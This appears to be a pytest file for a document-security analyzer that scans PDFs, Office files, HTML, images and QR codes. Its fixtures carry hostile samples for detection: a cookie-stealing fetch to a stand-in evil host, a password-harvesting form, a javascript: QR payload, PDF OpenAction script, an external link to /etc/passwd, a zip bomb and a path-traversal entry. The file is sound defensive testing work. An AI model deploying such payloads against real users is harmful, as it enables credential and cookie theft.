"""
M30 — Document / image / QR intelligence tests.

Covers the acceptance matrix: clean/noisy/rotated/multilingual-ish images,
scanned + text PDFs, DOCX, XLSX, HTML attachments, QR payloads (incl.
malicious schemes), malformed/oversized/password-protected inputs,
archive-bomb guards, resource limits and API compatibility.
"""

import asyncio
import io
import zipfile

import pytest

from document_module import signatures
from document_module.archive_guard import inspect_zip
from document_module.limits import MAX_DOC_BYTES, MAX_IMAGE_DIMENSION
from document_module.service import analyze_document


def _analyze(data: bytes, filename: str = "sample.bin", do_ocr: bool = True) -> dict:
    return asyncio.run(analyze_document(data, filename=filename, do_ocr=do_ocr))


def _sig_ids(report: dict) -> set:
    out = set()
    for det in (report.get("detectors") or {}).values():
        for s in det.get("signals") or []:
            out.add(s["id"])
    for s in (report.get("fusion") or {}).get("factors") or []:
        out.add(s["signal"])
    return out


# ── Fixture builders ────────────────────────────────────────────────────────

def _png_with_text(text: str, size=(700, 220), rotate: int = 0,
                   noise: bool = False) -> bytes:
    from PIL import Image, ImageDraw
    img = Image.new("RGB", size, "white")
    d = ImageDraw.Draw(img)
    d.text((30, size[1] // 2 - 10), text, fill="black")
    if noise:
        import random
        random.seed(7)
        px = img.load()
        for _ in range(3000):
            x, y = random.randrange(size[0]), random.randrange(size[1])
            px[x, y] = (random.randrange(256),) * 3
    if rotate:
        img = img.rotate(rotate, expand=True)
    buf = io.BytesIO()
    img.save(buf, "PNG")
    return buf.getvalue()


def _qr_png(payload: str) -> bytes:
    import qrcode
    img = qrcode.make(payload)
    buf = io.BytesIO()
    img.save(buf, "PNG")
    return buf.getvalue()


def _pdf_text(text: str) -> bytes:
    import pymupdf
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((72, 72), text)
    buf = io.BytesIO()
    doc.save(buf)
    doc.close()
    return buf.getvalue()


def _pdf_scanned() -> bytes:
    """PDF whose only page is a raster image (no text layer)."""
    import pymupdf
    from PIL import Image, ImageDraw
    img = Image.new("RGB", (600, 180), "white")
    d = ImageDraw.Draw(img)
    d.text((20, 80), "Your package is held. Pay now https://postpay-fee.example.com", fill="black")
    buf = io.BytesIO()
    img.save(buf, "PNG")
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_image(page.rect, stream=buf.getvalue())
    out = io.BytesIO()
    doc.save(out)
    doc.close()
    return out.getvalue()


def _pdf_with_js() -> bytes:
    """Minimal hand-crafted PDF carrying OpenAction/JavaScript markers."""
    return (b"%PDF-1.4\n"
            b"1 0 obj<</Type/Catalog/Pages 2 0 R/OpenAction<</S/JavaScript/JS(app.alert(1))>>>>endobj\n"
            b"2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
            b"3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 300]>>endobj\n"
            b"trailer<</Root 1 0 R>>\n%%EOF\n")


def _pdf_encrypted() -> bytes:
    import pymupdf
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((72, 72), "secret")
    buf = io.BytesIO()
    doc.save(buf, encryption=pymupdf.PDF_ENCRYPT_AES_256,
             owner_pw="owner", user_pw="user")
    doc.close()
    return buf.getvalue()


def _docx(paragraphs: list[str], external_link: str | None = None) -> bytes:
    import docx
    d = docx.Document()
    for p in paragraphs:
        d.add_paragraph(p)
    buf = io.BytesIO()
    d.save(buf)
    data = buf.getvalue()
    if external_link:
        # Inject an external relationship target into document.xml.rels.
        import re as _re
        zbuf = io.BytesIO()
        with zipfile.ZipFile(io.BytesIO(data)) as zin, \
                zipfile.ZipFile(zbuf, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                content = zin.read(item.filename)
                if item.filename == "word/_rels/document.xml.rels":
                    text = content.decode("utf-8")
                    text = text.replace(
                        "</Relationships>",
                        f'<Relationship Id="rId999" '
                        f'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
                        f'Target="{external_link}" TargetMode="External"/></Relationships>')
                    content = text.encode("utf-8")
                zout.writestr(item, content)
        return zbuf.getvalue()
    return data


def _xlsx(cells: dict) -> bytes:
    import openpyxl
    wb = openpyxl.Workbook()
    ws = wb.active
    for coord, val in cells.items():
        ws[coord] = val
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _zip_bombish() -> bytes:
    """ZIP with absurd compression ratio member."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "x" * 5_000_000)
        z.writestr("word/document.xml", "y" * 100)
    return buf.getvalue()


# ── Signature verification ──────────────────────────────────────────────────

def test_signature_png_pdf_docx_xlsx_html():
    assert signatures.sniff(_png_with_text("hi"))["kind"] == "png"
    assert signatures.sniff(_pdf_text("hi"))["kind"] == "pdf"
    assert signatures.sniff(_docx(["hi"]))["kind"] == "docx"
    assert signatures.sniff(_xlsx({"A1": "hi"}))["kind"] == "xlsx"
    assert signatures.sniff(b"<html><body>x</body></html>")["kind"] == "html"


def test_signature_ignores_extension():
    # PNG bytes named .pdf must still be detected as png.
    r = _analyze(_png_with_text("hi", size=(300, 100)), filename="evil.pdf", do_ocr=False)
    assert r["detected_format"] == "png"
    assert r["extension_mismatch"] is True


def test_signature_garbage_and_empty():
    assert signatures.sniff(b"")["kind"] == "unknown"
    assert signatures.sniff(b"\x00\x01\x02\x03" * 100)["kind"] == "unknown"
    r = _analyze(b"", filename="empty.bin")
    assert r["status"] == "failed" and r["reason"] == "empty_file"


def test_oversized_rejected():
    r = _analyze(b"x" * (MAX_DOC_BYTES + 1), filename="big.bin")
    assert r["status"] == "failed" and r["reason"] == "file_too_large"


def test_macro_enabled_rejected():
    # docm content-type inside a valid zip → detected as docm → rejected.
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml",
                   '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                   '<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>'
                   "</Types>")
        z.writestr("word/document.xml", "<x/>")
    r = _analyze(buf.getvalue(), filename="macro.docm")
    assert r["detected_format"] == "docm"
    assert r["status"] == "rejected"


# ── Images / OCR ────────────────────────────────────────────────────────────

def test_image_clean_text_ocr():
    data = _png_with_text("Welcome to our portal")
    r = _analyze(data, filename="photo.png")
    det = r["detectors"].get("image") or {}
    ocr = det.get("ocr") or {}
    assert ocr.get("mean_score") is not None
    excerpt = ((det.get("text_excerpt") or "") + " " +
               " ".join(l.get("text", "") for l in (det.get("ocr") or {}).get("lines", []))).lower()
    assert "welcome" in excerpt or "portal" in excerpt
    assert r["fusion"]["risk_level"] in ("clean", "inconclusive")


def test_image_ocr_extracts_url():
    data = _png_with_text("Pay now at https://invoice-secure.example.com/pay")
    r = _analyze(data, filename="scan.png")
    assert r["entities"]["url_count"] >= 1
    assert any("invoice-secure" in (u.get("host") or "")
               for u in r["urls_classified"])


def test_image_noisy_still_parses():
    data = _png_with_text("Account suspended verify now", noise=True)
    r = _analyze(data, filename="noisy.png")
    assert r["status"] == "completed"


def test_image_rotated_recovers():
    data = _png_with_text("Login required", rotate=90)
    r = _analyze(data, filename="rot.png")
    det = r["detectors"].get("image") or {}
    ocr = det.get("ocr") or {}
    # Rotation fallback should produce some text or honest empty result.
    assert ocr.get("status") in ("completed", "completed_empty")
    if ocr.get("text"):
        assert ocr.get("rotation_used") in (90, 270, 180)


def test_image_malformed_png():
    r = _analyze(b"\x89PNG\r\n\x1a\n" + b"garbage" * 50, filename="bad.png")
    assert r["status"] in ("failed", "completed")
    assert r["detected_format"] == "png"


def test_image_oversized_dimensions_rejected():
    from PIL import Image
    big = Image.new("RGB", (MAX_IMAGE_DIMENSION + 500, 100), "white")
    buf = io.BytesIO()
    big.save(buf, "PNG")
    r = _analyze(buf.getvalue(), filename="wide.png")
    img = r["detectors"].get("image") or {}
    assert img.get("status") == "failed"
    assert "dimension" in (img.get("reason") or "")


def test_qr_http_url_classified():
    r = _analyze(_qr_png("https://login-verify.example.com/auth"), filename="qr.png")
    det = r["detectors"].get("image") or {}
    qr = det.get("qr") or {}
    assert qr.get("metrics", {}).get("payload_count") == 1
    assert any(u.get("url", "").startswith("https://login-verify")
               for u in r["urls_classified"])


def test_qr_dangerous_scheme_flagged():
    r = _analyze(_qr_png("javascript:alert(document.cookie)"), filename="qr.png")
    assert "qr_dangerous_scheme" in _sig_ids(r)
    assert r["fusion"]["risk_level"] in ("suspicious", "phishing")


def test_qr_credential_payload_flagged():
    r = _analyze(_qr_png("WIFI:T:WPA;S:HomeNet;P:supersecretpassword;;"), filename="qr.png")
    assert "qr_credential_like_payload" in _sig_ids(r)


# ── PDF ─────────────────────────────────────────────────────────────────────

def test_pdf_text_urls_extracted():
    r = _analyze(_pdf_text("Invoice: pay at https://billing-fake.example.com/pay"),
                 filename="inv.pdf")
    assert r["detected_format"] == "pdf"
    assert r["entities"]["url_count"] >= 1
    det = r["detectors"].get("pdf") or {}
    assert det.get("pages") == 1


def test_pdf_scanned_ocr_fallback():
    r = _analyze(_pdf_scanned(), filename="scan.pdf", do_ocr=True)
    det = r["detectors"].get("pdf") or {}
    assert det.get("scanned") is True
    ocr = det.get("ocr") or {}
    assert ocr.get("status") in ("completed", "completed_empty", "failed")
    # Either OCR found the URL or it honestly reports empty.
    if ocr.get("text"):
        assert r["entities"]["url_count"] >= 1 or "http" in ocr["text"]


def test_pdf_active_content_markers():
    r = _analyze(_pdf_with_js(), filename="evil.pdf")
    ids = _sig_ids(r)
    assert "pdf_javascript" in ids or "pdf_open_action" in ids


def test_pdf_password_protected_unavailable():
    r = _analyze(_pdf_encrypted(), filename="locked.pdf")
    det = r["detectors"].get("pdf") or {}
    # Either detected as encrypted-unavailable or failed gracefully.
    assert det.get("status") in ("unavailable", "failed", None) or \
           r["status"] in ("completed", "failed")
    assert "password" in str(r["limitations"]).lower() or \
           "password" in str(det.get("limitations", "")).lower() or \
           det.get("status") == "unavailable"


def test_pdf_malformed():
    r = _analyze(b"%PDF-1.4 broken" + b"\x00" * 100, filename="bad.pdf")
    assert r["status"] in ("failed", "completed")
    det = r["detectors"].get("pdf") or {}
    assert det.get("status") in ("failed", "completed", "unavailable")


# ── Office documents ────────────────────────────────────────────────────────

def test_docx_text_and_url():
    r = _analyze(_docx(["Welcome", "Verify at https://secure-login.example.com"]),
                 filename="letter.docx")
    assert r["detected_format"] == "docx"
    assert r["entities"]["url_count"] >= 1


def test_docx_external_relationship_flagged():
    data = _docx(["Invoice attached"], external_link="https://evil-c2.example.com/x")
    r = _analyze(data, filename="inv.docx")
    det = r["detectors"].get("office") or {}
    ids = {s["id"] for s in det.get("signals") or []}
    assert "docx_external_relationship" in ids or \
           any("evil-c2" in (u.get("url") or "") for u in r["urls_classified"])


def test_docx_embedded_object_flagged():
    # Build a docx with an embeddings part.
    base = _docx(["hello"])
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base)) as zin, \
            zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            zout.writestr(item, zin.read(item.filename))
        zout.writestr("word/embeddings/oleObject1.bin", b"MZ" + b"\x00" * 100)
    r = _analyze(buf.getvalue(), filename="with_obj.docx")
    ids = _sig_ids(r)
    assert "docx_embedded_object" in ids


def test_xlsx_hyperlink_formula_flagged():
    r = _analyze(_xlsx({"A1": '=HYPERLINK("https://bad.example.com","Click")',
                        "B1": "normal"}), filename="book.xlsx")
    det = r["detectors"].get("office") or {}
    ids = {s["id"] for s in det.get("signals") or []}
    assert "xlsx_dangerous_formula" in ids
    assert r["entities"]["url_count"] >= 1


def test_xlsx_external_link_flagged():
    base = _xlsx({"A1": "data"})
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base)) as zin, \
            zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            zout.writestr(item, zin.read(item.filename))
        zout.writestr("xl/externalLinks/externalLink1.xml", "<externalLink/>")
        zout.writestr("xl/externalLinks/_rels/externalLink1.xml.rels",
                      '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="file:///etc/passwd" TargetMode="External"/>'
                      "</Relationships>")
    r = _analyze(buf.getvalue(), filename="ext.xlsx")
    ids = _sig_ids(r)
    assert "xlsx_external_link" in ids


# ── HTML attachment ─────────────────────────────────────────────────────────

def test_html_password_form_flagged():
    html = (b'<html><body><form action="https://evil.example.com/c">'
            b'<input type="password" name="pw"><button>Login</button></form>'
            b'<a href="https://phish.example.com">verify</a></body></html>')
    r = _analyze(html, filename="page.html")
    assert r["detected_format"] == "html"
    assert "html_password_fields" in _sig_ids(r)
    assert r["entities"]["url_count"] >= 2


def test_html_scripts_never_executed():
    html = b'<html><body><script>fetch("https://evil.example.com/steal?c="+document.cookie)</script></body></html>'
    r = _analyze(html, filename="x.html")
    assert r["status"] == "completed"
    # Script content contributes no URL entity (only markup links count).
    assert not any("steal" in (u.get("url") or "") for u in r["urls_classified"])


# ── Archive / resource guards ───────────────────────────────────────────────

def test_zip_bomb_rejected_by_guard():
    data = _zip_bombish()
    res = inspect_zip(data)
    assert res["ok"] is False
    assert any("compression_ratio" in e or "uncompressed" in e for e in res["errors"])


def test_zip_traversal_rejected():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("../evil.txt", "x")
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<x/>")
    res = inspect_zip(buf.getvalue())
    assert res["ok"] is False
    assert any("path_traversal" in e for e in res["errors"])


def test_docx_fails_closed_on_bad_zip():
    # Valid signature but corrupt deflate stream.
    data = b"PK\x03\x04" + b"\x00" * 200
    r = _analyze(data, filename="corrupt.docx")
    # Either detected docx→failed, or unknown→unsupported; never crashes.
    assert r["status"] in ("failed", "unsupported", "completed")


# ── Entities & fusion ───────────────────────────────────────────────────────

def test_entity_correlation_dedupes_and_caps():
    text = " ".join(f"see https://site{i}.example.com" for i in range(80))
    from document_module.entities import extract_entities
    e = extract_entities(text)
    assert len(e["urls"]) <= 50


def test_fusion_report_shape():
    r = _analyze(_pdf_text("hello world"), filename="plain.pdf", do_ocr=False)
    f = r["fusion"]
    for key in ("risk_level", "risk_index", "confidence", "factors",
                "verdict_note", "category_scores"):
        assert key in f
    assert r["investigation_id"].startswith("doc-")
    assert r["narrative"]
    assert "elapsed_ms" in r


def test_corrupt_pdf_is_inconclusive_not_clean():
    """M79 closeout: an unparseable PDF must not be labelled 'clean'."""
    r = _analyze(b"%PDF-1.4\nthis is not a real pdf body",
                 filename="corrupt.pdf", do_ocr=False)
    assert r["detectors"]["pdf"]["status"] == "failed"
    f = r["fusion"]
    assert f["risk_level"] == "inconclusive"
    assert f["inconclusive_reason"] == "no detector completed analysis"
    assert f["risk_index"] == 0


def test_valid_pdf_still_clean():
    r = _analyze(_pdf_text("hello world"), filename="plain.pdf", do_ocr=False)
    assert r["fusion"]["risk_level"] == "clean"
    assert r["fusion"]["inconclusive_reason"] is None


def test_fusion_unit_failed_detector():
    from document_module.fusion import fuse_document_risk
    f = fuse_document_risk({"pdf": {"signals": [], "status": "failed"}})
    assert f["risk_level"] == "inconclusive"
    f2 = fuse_document_risk({"pdf": {"signals": [], "status": "completed"}})
    assert f2["risk_level"] == "clean"


def test_no_raw_content_retained():
    secret = "SUPERSECRET-TOKEN-12345"
    data = _docx([f"token is {secret}"])
    r = _analyze(data, filename="doc.docx")
    # Narrative/report must not echo large raw body; signals are summaries.
    assert secret not in (r.get("narrative") or "")


# ── API ─────────────────────────────────────────────────────────────────────

def test_api_endpoint_accepts_html(tmp_path):
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient
    from main import app
    client = TestClient(app)
    html = b"<html><body><p>Monthly newsletter</p></body></html>"
    resp = client.post("/api/documents/analyze/",
                       files={"file": ("news.html", html, "text/html")},
                       data={"do_ocr": "false"})
    assert resp.status_code == 200
    body = resp.json()
    assert body["detected_format"] == "html"
    assert "fusion" in body


def test_api_endpoint_rejects_oversized():
    from fastapi.testclient import TestClient
    from main import app
    client = TestClient(app)
    big = b"A" * (MAX_DOC_BYTES + 2)
    resp = client.post("/api/documents/analyze/",
                       files={"file": ("big.bin", big, "application/octet-stream")})
    assert resp.status_code == 413


def test_api_backward_compat_email_still_works():
    """Email endpoint unaffected by document module."""
    from fastapi.testclient import TestClient
    from main import app
    client = TestClient(app)
    eml = (b"From: a@b.com\r\nTo: c@d.com\r\nSubject: hi\r\n\r\nbody")
    resp = client.post("/api/email/analyze/",
                       files={"file": ("m.eml", eml, "message/rfc822")},
                       data={"do_dns": "false"})
    assert resp.status_code == 200
    assert "fusion" in resp.json()
